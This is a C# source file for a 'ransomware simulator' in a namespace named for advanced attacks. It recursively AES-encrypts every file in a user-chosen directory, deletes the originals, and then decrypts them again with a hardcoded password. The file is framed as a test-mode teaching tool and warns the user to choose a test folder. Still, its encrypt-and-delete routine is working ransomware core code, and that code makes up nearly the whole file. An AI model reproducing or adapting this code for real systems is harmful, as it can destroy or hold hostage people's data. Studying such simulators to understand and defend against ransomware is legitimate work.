using System;
using System.IO;
using System.Security.Cryptography;
using System.Text;

namespace Infrastructure_and_Advanced_Attacks
{
    public static class RansomwareSimulator
    {
        public static void Run()
        {
            Console.WriteLine("Running Ransomware Simulator (Test Mode)...");
            Console.Write("Enter directory path to simulate encryption (WARNING: Use a test folder): ");
            string? path = Console.ReadLine();

            if (!string.IsNullOrEmpty(path) && Directory.Exists(path))
            {
                string password = "StrongPassword123!";
                EncryptDirectory(path, password);
                Console.WriteLine("Encryption simulation complete.");
                
                Console.WriteLine("Press Enter to decrypt...");
                Console.ReadLine();
                
                DecryptDirectory(path, password);
                Console.WriteLine("Decryption complete.");
            }
            else
            {
                Console.WriteLine("Directory not found or invalid input.");
            }
        }

        private static void EncryptDirectory(string path, string password)
        {
            var files = Directory.GetFiles(path, "*.*", SearchOption.AllDirectories);
            foreach (var file in files)
            {
                if (file.EndsWith(".enc")) continue;
                
                Console.WriteLine($"Encrypting: {file}");
                EncryptFile(file, file + ".enc", password);
                File.Delete(file);
            }
        }

        private static void DecryptDirectory(string path, string password)
        {
            var files = Directory.GetFiles(path, "*.enc", SearchOption.AllDirectories);
            foreach (var file in files)
            {
                Console.WriteLine($"Decrypting: {file}");
                string originalName = file.Substring(0, file.Length - 4);
                DecryptFile(file, originalName, password);
                File.Delete(file);
            }
        }

        private static void EncryptFile(string inputFile, string outputFile, string password)
        {
            // Simple AES Encryption for simulation
            byte[] salt = new byte[] { 1, 2, 3, 4, 5, 6, 7, 8 };
            using (Aes aes = Aes.Create())
            {
                // Updated to use Pbkdf2 static method instead of obsolete constructor
                byte[] keyBytes = Rfc2898DeriveBytes.Pbkdf2(
                    Encoding.UTF8.GetBytes(password),
                    salt,
                    1000,
                    HashAlgorithmName.SHA256,
                    48 // 32 bytes for Key + 16 bytes for IV
                );

                aes.Key = keyBytes[0..32];
                aes.IV = keyBytes[32..48];

                using (FileStream fsOut = new FileStream(outputFile, FileMode.Create))
                using (CryptoStream cs = new CryptoStream(fsOut, aes.CreateEncryptor(), CryptoStreamMode.Write))
                using (FileStream fsIn = new FileStream(inputFile, FileMode.Open))
                {
                    fsIn.CopyTo(cs);
                }
            }
        }

        private static void DecryptFile(string inputFile, string outputFile, string password)
        {
            byte[] salt = new byte[] { 1, 2, 3, 4, 5, 6, 7, 8 };
            using (Aes aes = Aes.Create())
            {
                // Updated to use Pbkdf2 static method instead of obsolete constructor
                byte[] keyBytes = Rfc2898DeriveBytes.Pbkdf2(
                    Encoding.UTF8.GetBytes(password),
                    salt,
                    1000,
                    HashAlgorithmName.SHA256,
                    48 // 32 bytes for Key + 16 bytes for IV
                );

                aes.Key = keyBytes[0..32];
                aes.IV = keyBytes[32..48];

                using (FileStream fsOut = new FileStream(outputFile, FileMode.Create))
                using (CryptoStream cs = new CryptoStream(fsOut, aes.CreateDecryptor(), CryptoStreamMode.Write))
                using (FileStream fsIn = new FileStream(inputFile, FileMode.Open))
                {
                    fsIn.CopyTo(cs);
                }
            }
        }
    }
}
